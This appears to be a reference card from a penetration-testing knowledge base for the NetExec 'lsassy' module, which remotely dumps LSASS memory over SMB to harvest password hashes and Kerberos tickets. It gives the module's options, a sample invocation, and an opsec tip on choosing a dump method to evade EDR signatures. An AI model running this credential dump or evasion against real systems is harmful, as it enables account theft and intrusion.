# lsassy

`Admin-tier` · protocols: `smb` · category: Credential Dumping

Dump lsass and parse the result remotely with lsassy

- **Phase:** `credential-access`
- **Requires:** admin-cred
- **Produces:** hashes

## Opsec

Dumps lsass memory remotely (via comsvcs/procdump/other method); likely flagged by EDR.

## Notes

The most common lsass-dump-and-parse module; pick METHOD to dodge specific EDR signatures.

## Module options

```text
METHOD              Method to use to dump lsass.exe with lsassy
DUMP_TICKETS        If set, will dump Kerberos tickets (Default: True)
SAVE_DIR            Directory to save dumped tickets
SAVE_TYPE           Type of ticket to save, either 'kirbi' or 'ccache' (Default: 'ccache')
```

## Example

```bash
nxc smb <target> -u user -p pass -M lsassy
```

Source: `nxc/modules/lsassy.py` (241 lines)